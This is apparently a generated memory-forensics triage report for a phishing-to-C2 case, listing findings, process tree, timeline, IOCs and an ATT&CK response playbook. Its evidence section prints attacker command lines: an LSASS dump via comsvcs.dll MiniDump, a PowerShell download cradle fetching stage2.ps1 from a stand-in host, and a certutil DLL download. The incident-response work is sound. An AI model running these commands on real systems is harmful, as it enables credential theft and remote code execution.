# Memory Triage Report: case-phish-c2

Generated 2026-12-19 11:47 UTC by memtriage 0.1.0

## Summary

**Risk: CRITICAL** (score 295) across 18 processes. Findings: 3 critical, 6 high, 2 medium, 1 low.

## Findings

| Severity | PID | Process | Finding | ATT&CK |
|---|---|---|---|---|
| CRITICAL | 4512 | rundll32.exe | LSASS credential dumping command | T1003.001 |
| CRITICAL | 4700 | rundll32.exe | Injected executable memory | T1055 |
| CRITICAL | 4800 | update.exe | Process hidden from the active process list (possible DKOM rootkit) | T1014 |
| HIGH | 4388 | powershell.exe | winword.exe spawned powershell.exe | T1204.002, T1059 |
| HIGH | 4388 | powershell.exe | Suspicious PowerShell command line | T1059.001, T1027, T1105 |
| HIGH | 4388 | powershell.exe | Suspicious outbound connection | T1071 |
| HIGH | 4560 | certutil.exe | Living-off-the-land binary abuse: certutil download | T1105 |
| HIGH | 4620 | svchost.exe | System process name used by a suspicious process: svchost.exe | T1036.005 |
| HIGH | 4700 | rundll32.exe | Suspicious outbound connection | T1071 |
| MEDIUM | 4620 | svchost.exe | Executable running from a user-writable folder | T1204.002 |
| MEDIUM | 4700 | rundll32.exe | DLL loaded from a user-writable folder | T1574.002 |
| LOW | 3020 | chrome.exe | Injected executable memory | T1055 |

### Evidence

**1. LSASS credential dumping command** (PID 4512)

```
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 652 C:\Users\Public\l.dmp full
```

**2. Injected executable memory** (PID 4700)

```
PAGE_EXECUTE_READWRITE private region at 0x2a40000 starts with an MZ header (a full PE file mapped into memory)
```

**3. Process hidden from the active process list (possible DKOM rootkit)** (PID 4800)

```
update.exe (PID 4800) found by psscan but not by pslist and has no exit time
```

**4. winword.exe spawned powershell.exe** (PID 4388)

```
winword.exe (PID 4120) -> powershell.exe (PID 4388); document or browser launching a shell is a common phishing execution chain
```

**5. Suspicious PowerShell command line** (PID 4388)

```
Indicators: encoded command, hidden window, Invoke-Expression, download cradle, no profile
Decoded payload: IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.45/stage2.ps1')
```

**6. Suspicious outbound connection** (PID 4388)

```
TCPv4 10.0.5.23:49802 -> 203.0.113.45:80 (CLOSED); powershell.exe should not normally talk to the internet
```

**7. Living-off-the-land binary abuse: certutil download** (PID 4560)

```
certutil.exe -urlcache -split -f http://203.0.113.45/msupd.dll C:\Users\jdoe\AppData\Local\Temp\msupd.dll
```

**8. System process name used by a suspicious process: svchost.exe** (PID 4620)

```
unexpected parent powershell.exe; unexpected path C:\Users\jdoe\AppData\Roaming\svchost.exe
```

**9. Suspicious outbound connection** (PID 4700)

```
TCPv4 10.0.5.23:49815 -> 203.0.113.45:4444 (ESTABLISHED); rundll32.exe should not normally talk to the internet; remote port 4444 is common for C2 frameworks
```

**10. Executable running from a user-writable folder** (PID 4620)

```
C:\Users\jdoe\AppData\Roaming\svchost.exe
```

**11. DLL loaded from a user-writable folder** (PID 4700)

```
C:\Users\jdoe\AppData\Local\Temp\msupd.dll
```

**12. Injected executable memory** (PID 3020)

```
PAGE_EXECUTE_READWRITE private region at 0x1f00000; likely JIT-compiled code, review only if other findings involve this process
```

## Process tree

```
System (4)
    smss.exe (340)
        csrss.exe (432)
        wininit.exe (508)
            services.exe (640)
                svchost.exe (780)
                svchost.exe (912)
            lsass.exe (652)
        winlogon.exe (560)
explorer.exe (2140)
    chrome.exe (3020)  <-- LOW
    OUTLOOK.EXE (3300)
        WINWORD.EXE (4120)
            powershell.exe (4388)  <-- HIGH
                rundll32.exe (4512)  <-- CRITICAL
                certutil.exe (4560)  <-- HIGH
                svchost.exe (4620)  <-- HIGH
                rundll32.exe (4700)  <-- CRITICAL
```

## Timeline

| Time (UTC) | Event | Detail |
|---|---|---|
| 2026-11-03T14:00:00+00:00 | process start | System (4) |
| 2026-11-03T14:00:01+00:00 | process start | smss.exe (340) |
| 2026-11-03T14:00:02+00:00 | process start | csrss.exe (432) |
| 2026-11-03T14:00:02+00:00 | process start | wininit.exe (508) |
| 2026-11-03T14:00:02+00:00 | process start | winlogon.exe (560) |
| 2026-11-03T14:00:03+00:00 | process start | services.exe (640) |
| 2026-11-03T14:00:03+00:00 | process start | lsass.exe (652) |
| 2026-11-03T14:00:04+00:00 | process start | svchost.exe (780) |
| 2026-11-03T14:00:04+00:00 | process start | svchost.exe (912) |
| 2026-11-03T14:00:05+00:00 | network connection | svchost.exe (912) -> 0.0.0.0:0 |
| 2026-11-03T14:01:10+00:00 | process start | explorer.exe (2140) |
| 2026-11-03T14:02:00+00:00 | process start | chrome.exe (3020) ⚠ |
| 2026-11-03T14:02:05+00:00 | network connection | chrome.exe (3020) -> 198.51.100.20:443 ⚠ |
| 2026-11-03T14:02:30+00:00 | process start | OUTLOOK.EXE (3300) |
| 2026-11-03T14:09:12+00:00 | process start | WINWORD.EXE (4120) |
| 2026-11-03T14:09:15+00:00 | process start | powershell.exe (4388) ⚠ |
| 2026-11-03T14:09:16+00:00 | network connection | powershell.exe (4388) -> 203.0.113.45:80 ⚠ |
| 2026-11-03T14:09:18+00:00 | process start | certutil.exe (4560) ⚠ |
| 2026-11-03T14:09:21+00:00 | process start | rundll32.exe (4700) ⚠ |
| 2026-11-03T14:09:25+00:00 | network connection | rundll32.exe (4700) -> 203.0.113.45:4444 ⚠ |
| 2026-11-03T14:11:02+00:00 | process start | rundll32.exe (4512) ⚠ |
| 2026-11-03T14:12:40+00:00 | process start | svchost.exe (4620) ⚠ |

## Indicators of compromise

- `203.0.113.45`
- `203.0.113.45:4444`
- `203.0.113.45:80`
- `C:\Users\jdoe\AppData\Local\Temp\msupd.dll`
- `C:\Users\jdoe\AppData\Roaming\svchost.exe`
- `http://203.0.113.45/msupd.dll`
- `http://203.0.113.45/stage2.ps1`

## MITRE ATT&CK techniques and response playbook

### [T1003.001](https://attack.mitre.org/techniques/T1003/001/) OS Credential Dumping: LSASS Memory (Credential Access)

- [ ] Assume every credential cached on the host is compromised; reset privileged and service accounts that logged on
- [ ] Hunt for lateral movement from this host using the dumped accounts
- [ ] Enable LSASS protection (RunAsPPL / Credential Guard) as a hardening action

### [T1014](https://attack.mitre.org/techniques/T1014/) Rootkit (Defense Evasion)

- [ ] Treat the host as fully compromised; do not trust live-response tools on it
- [ ] Compare pslist and psscan results and dump the hidden process for analysis
- [ ] Plan for reimaging rather than cleaning

### [T1027](https://attack.mitre.org/techniques/T1027/) Obfuscated Files or Information (Defense Evasion)

- [ ] Decode or deobfuscate the content and record the clear-text payload in the case notes

### [T1036.005](https://attack.mitre.org/techniques/T1036/005/) Masquerading: Match Legitimate Name or Location (Defense Evasion)

- [ ] Verify the binary path and signature of the process that uses a system name
- [ ] Hash the file and check it against threat intelligence

### [T1055](https://attack.mitre.org/techniques/T1055/) Process Injection (Defense Evasion / Privilege Escalation)

- [ ] Isolate the host from the network (EDR containment) before rebooting, to keep volatile evidence
- [ ] Dump the injected memory regions (vol windows.malfind --dump) and hash them for threat intel lookups
- [ ] Identify the injecting process and its parent to find the initial execution point

### [T1059](https://attack.mitre.org/techniques/T1059/) Command and Scripting Interpreter (Execution)

- [ ] Review the full command line and the parent process that launched it
- [ ] Check whether the same interpreter chain appears on other hosts

### [T1059.001](https://attack.mitre.org/techniques/T1059/001/) Command and Scripting Interpreter: PowerShell (Execution)

- [ ] Decode the PowerShell command line and extract URLs, IPs and dropped file paths as IOCs
- [ ] Pull PowerShell Script Block (4104) and Module (4103) logs for the same time window
- [ ] Search the fleet for the same command line or parent process pattern

### [T1071](https://attack.mitre.org/techniques/T1071/) Application Layer Protocol (C2) (Command and Control)

- [ ] Block the remote IP and port at the firewall and search network logs for other internal hosts talking to it
- [ ] Capture traffic to the remote endpoint if the host is still online, then contain the host

### [T1105](https://attack.mitre.org/techniques/T1105/) Ingress Tool Transfer (Command and Control)

- [ ] Block the download URL and domain at the proxy and DNS layer
- [ ] Recover the downloaded file from disk or memory and hash it

### [T1204.002](https://attack.mitre.org/techniques/T1204/002/) User Execution: Malicious File (Execution)

- [ ] Identify the document or file the user opened and quarantine it from mail and file shares
- [ ] Find other recipients of the same phishing email and purge it from their mailboxes
- [ ] Reset the affected user's credentials and review recent sign-ins

### [T1574.002](https://attack.mitre.org/techniques/T1574/002/) Hijack Execution Flow: DLL Side-Loading (Persistence / Defense Evasion)

- [ ] Collect the DLL from the user-writable path and hash it
- [ ] Check what legitimate program loads it and how it got there
